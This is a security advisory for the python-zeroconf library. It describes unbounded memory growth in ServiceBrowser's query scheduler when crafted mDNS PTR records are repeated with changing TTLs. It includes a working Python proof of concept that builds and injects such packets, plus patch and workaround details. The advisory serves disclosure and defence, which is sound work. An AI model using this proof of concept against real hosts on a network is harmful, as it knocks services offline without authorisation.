---
title: Cancelled query-scheduler entries retained in ServiceBrowser allow LAN-local memory exhaustion via repeated PTR records
summary: Anyone on the local network can keep re-sending one PTR record with a new TTL, and zeroconf's service browser keeps an entry for every copy and never frees them.
ghsa: GHSA-cm58-fmpp-2759
repo: python-zeroconf/python-zeroconf
severity: medium
cvss: CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H
score: 6.5
cwes: [CWE-400]
ecosystem: pypi
packages:
  - { name: zeroconf, affected: '<= 0.154.0', patched: 0.154.1 }
fixes:
  - https://github.com/python-zeroconf/python-zeroconf/pull/1953
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: bdraco, role: remediation_developer }
  - { login: bdraco, role: coordinator }
timeline:
  - { date: 2026-09-25, event: reported }
  - { date: 2026-12-08, event: triaged }
  - { date: 2026-12-08, event: patched }
  - { date: 2026-12-08, event: released, note: 0.154.1 }
  - { date: 2026-12-09, event: published }
links:
  - { label: 0.154.1 release notes, url: 'https://github.com/python-zeroconf/python-zeroconf/releases/tag/0.154.1' }
---

## Summary

A host running a `ServiceBrowser` / `AsyncServiceBrowser` keeps a per-alias refresh schedule in `QueryScheduler._query_heap`. When an inbound PTR record for a browsed type is delivered again for the same alias, `reschedule_ptr_first_refresh` marks the current scheduled entry `cancelled = True` and pushes a fresh one, but leaves the cancelled entry in the heap. Cancelled entries are only discarded once they reach the head of the min-heap in `_process_ready_types`. An attacker who sets a large TTL keeps every entry's refresh time far in the future, so the head is never due and the cancelled entries are never reclaimed. The heap grows for every PTR the attacker sends and is only cleared when the browser stops.

The DNS record cache is not a backstop: `DNSPointer` equality ignores TTL, so re-sending the same (name, alias) with a different TTL keeps exactly one record in the cache. `_MAX_CACHE_RECORDS` therefore never trips while `_query_heap` grows without bound.

Any LAN peer can reach this. mDNS responses are unauthenticated link-local multicast (also accepted by unicast to udp/5353), and browsing for services is the library's primary use.

## Proof of concept

Against `zeroconf` 0.151.3 from PyPI:

```python
import asyncio, struct
from zeroconf import IPVersion
from zeroconf.asyncio import AsyncZeroconf, AsyncServiceBrowser
from zeroconf._protocol.incoming import DNSIncoming

BROWSE, ALIAS = "_http._tcp.local.", "x._http._tcp.local."

def enc(name):
    out = b""
    for label in name.rstrip(".").split("."):
        out += bytes([len(label)]) + label.encode()
    return out + b"\x00"

def ptr_response(ttl):
    header = struct.pack(">HHHHHH", 0, 0x8400, 0, 1, 0, 0)
    rdata = enc(ALIAS)
    answer = enc(BROWSE) + struct.pack(">HHIH", 12, 1, ttl, len(rdata)) + rdata
    return header + answer

async def main():
    aiozc = AsyncZeroconf(ip_version=IPVersion.V4Only)
    zc = aiozc.zeroconf
    browser = AsyncServiceBrowser(zc, BROWSE, handlers=[lambda **k: None])
    await asyncio.sleep(0.3)
    for i in range(20000):
        ttl = 2000 + i * 14  # each refresh time > 10s past the last, so no churn-guard reuse
        zc.record_manager.async_updates_from_response(DNSIncoming(ptr_response(ttl)))
    heap = browser.query_scheduler._query_heap
    cache = list(zc.cache.async_entries_with_name(BROWSE))
    print("heap entries:", len(heap), "cache records:", len(cache))
    await aiozc.async_close()

asyncio.run(main())
```

Output: `heap entries: 20000 cache records: 1`. The heap holds one retained entry per packet while the cache holds a single record. 60000 packets retain ~12 MB and never free it. A single response can carry a few hundred PTR records, so one packet leaves a few hundred permanent entries. An announce (large TTL) then goodbye (TTL 0) pair triggers the same accumulation through `cancel_ptr_refresh`.

## Impact

Unauthenticated memory (and, secondarily, CPU) exhaustion against any host running a service browser, which is the common configuration and is typically long-lived. The growth is unbounded and persists until the browser is stopped. Impact is availability only; there is no spoofing, corruption, or disclosure. The record-cache and PTR minimum-TTL protections do not bound it, because the entries accumulate in the scheduler heap rather than the cache.

## Scope

The project's security policy lists in scope "Memory-safety, parsing, or denial-of-service issues triggered by crafted mDNS / DNS-SD packets reaching `DNSIncoming`, the record cache, the service registry, or listener callbacks." The `ServiceBrowser` is a record-update listener, and this is reached from crafted mDNS packets.

## Patches

Fixed in `zeroconf` 0.154.1 ([PR #1953](https://github.com/python-zeroconf/python-zeroconf/pull/1953)). The scheduler now compacts `_query_heap` once cancelled entries outnumber live ones, and keys entries by the case-folded alias so case variants of one alias share a single entry, matching the cache. Upgrade to `>= 0.154.1`.

## Workarounds

There is no in-process workaround; upgrading is the fix. Otherwise, restrict mDNS (UDP/5353) to trusted Layer-2 segments via AP client isolation, guest-network separation, or host firewall rules.
